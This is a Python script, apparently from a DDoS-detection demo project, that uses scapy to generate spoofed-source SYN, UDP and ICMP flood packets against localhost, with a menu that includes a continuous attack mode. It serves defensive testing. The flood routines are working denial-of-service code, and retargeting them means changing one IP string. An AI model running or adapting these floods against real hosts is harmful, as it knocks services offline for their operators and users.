#!/usr/bin/env python3
"""
DDoS Traffic Generator - Enhanced Version
=========================================
Generates different types of traffic for testing the DDoS detection system.
"""

import time
from scapy.all import *
import random
import threading

class TrafficGenerator:
    def __init__(self):
        self.target_ip = "127.0.0.1"
        self.source_ips = [f"192.168.1.{i}" for i in range(10, 50)]
        
    def generate_ddos_flood(self, packets=100, delay=0.01):
        """Generate DDoS flood attack (SYN flood)"""
        print(f"🚨 Generating DDoS SYN Flood Attack ({packets} packets)...")
        
        for i in range(packets):
            # Random source IP and port
            src_ip = random.choice(self.source_ips)
            src_port = random.randint(1024, 65535)
            dst_port = random.choice([80, 443, 22, 21, 25])
            
            # Create SYN flood packet
            pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                sport=src_port, 
                dport=dst_port, 
                flags="S",  # SYN flag
                seq=random.randint(1000, 9000)
            )
            
            send(pkt, verbose=0)
            
            if delay > 0:
                time.sleep(delay)
                
            if (i + 1) % 25 == 0:
                print(f"   Sent {i + 1}/{packets} attack packets...")
        
        print(f"✅ DDoS attack simulation completed!")
    
    def generate_udp_flood(self, packets=50, delay=0.02):
        """Generate UDP flood attack"""
        print(f"🚨 Generating UDP Flood Attack ({packets} packets)...")
        
        for i in range(packets):
            src_ip = random.choice(self.source_ips)
            src_port = random.randint(1024, 65535)
            dst_port = random.choice([53, 123, 161, 1900])
            
            # Create UDP flood packet with random payload
            payload = "A" * random.randint(50, 1000)
            pkt = IP(src=src_ip, dst=self.target_ip) / UDP(
                sport=src_port, 
                dport=dst_port
            ) / payload
            
            send(pkt, verbose=0)
            
            if delay > 0:
                time.sleep(delay)
        
        print(f"✅ UDP flood simulation completed!")
    
    def generate_normal_traffic(self, packets=30, delay=0.1):
        """Generate normal-looking traffic"""
        print(f"✅ Generating Normal Traffic ({packets} packets)...")
        
        for i in range(packets):
            # Normal HTTP request simulation
            src_ip = random.choice(["192.168.1.100", "192.168.1.101", "192.168.1.102"])
            
            pkt = IP(src=src_ip, dst=self.target_ip) / TCP(
                sport=random.randint(32768, 65535),
                dport=80,
                flags="A",  # ACK flag (normal connection)
                seq=random.randint(1000, 9000)
            ) / "GET / HTTP/1.1\r\nHost: example.com\r\n\r\n"
            
            send(pkt, verbose=0)
            
            if delay > 0:
                time.sleep(delay)
        
        print(f"✅ Normal traffic simulation completed!")
    
    def generate_icmp_flood(self, packets=40):
        """Generate ICMP flood (ping flood)"""
        print(f"🚨 Generating ICMP Flood ({packets} packets)...")
        
        for i in range(packets):
            src_ip = random.choice(self.source_ips)
            
            pkt = IP(src=src_ip, dst=self.target_ip) / ICMP() / ("X" * random.randint(56, 1500))
            
            send(pkt, verbose=0)
            
            if i % 10 == 0:
                time.sleep(0.1)  # Small delay every 10 packets
        
        print(f"✅ ICMP flood simulation completed!")

def interactive_menu():
    """Interactive menu for traffic generation"""
    generator = TrafficGenerator()
    
    while True:
        print("\n" + "="*50)
        print("🌐 TRAFFIC GENERATOR FOR DDOS DETECTION DEMO")
        print("="*50)
        print("1. 🚨 Generate DDoS SYN Flood (High Attack Rate)")
        print("2. 🚨 Generate UDP Flood Attack")
        print("3. 🚨 Generate ICMP Flood")
        print("4. ✅ Generate Normal Traffic")
        print("5. 🎯 Mixed Traffic (Normal + Attack)")
        print("6. 🔄 Continuous Attack Mode")
        print("7. ❌ Exit")
        print("-"*50)
        
        choice = input("Choose traffic type (1-7): ").strip()
        
        if choice == "1":
            packets = int(input("Number of attack packets (default 100): ") or "100")
            generator.generate_ddos_flood(packets)
            
        elif choice == "2":
            packets = int(input("Number of UDP packets (default 50): ") or "50")
            generator.generate_udp_flood(packets)
            
        elif choice == "3":
            packets = int(input("Number of ICMP packets (default 40): ") or "40")
            generator.generate_icmp_flood(packets)
            
        elif choice == "4":
            packets = int(input("Number of normal packets (default 30): ") or "30")
            generator.generate_normal_traffic(packets)
            
        elif choice == "5":
            print("🎯 Generating mixed traffic...")
            generator.generate_normal_traffic(20, 0.2)
            time.sleep(1)
            generator.generate_ddos_flood(60, 0.05)
            time.sleep(1)
            generator.generate_normal_traffic(15, 0.3)
            
        elif choice == "6":
            print("🔄 Starting continuous attack mode...")
            print("   Press Ctrl+C to stop")
            try:
                while True:
                    generator.generate_ddos_flood(50, 0.02)
                    time.sleep(2)
            except KeyboardInterrupt:
                print("\n⏹️ Continuous attack stopped")
                
        elif choice == "7":
            print("👋 Exiting traffic generator")
            break
            
        else:
            print("❌ Invalid choice. Please try again.")

def main():
    print("🚨 DDoS Traffic Generator")
    print("========================")
    print("⚠️  WARNING: Use only for testing on your own systems!")
    print("🎯 Target IP: 127.0.0.1 (localhost)")
    
    # Check if running as root (required for packet injection)
    import os
    if os.geteuid() != 0:
        print("\n❌ This script requires root privileges!")
        print("   Please run: sudo python3 generate_traffic.py")
        return
    
    interactive_menu()

if __name__ == "__main__":
    main()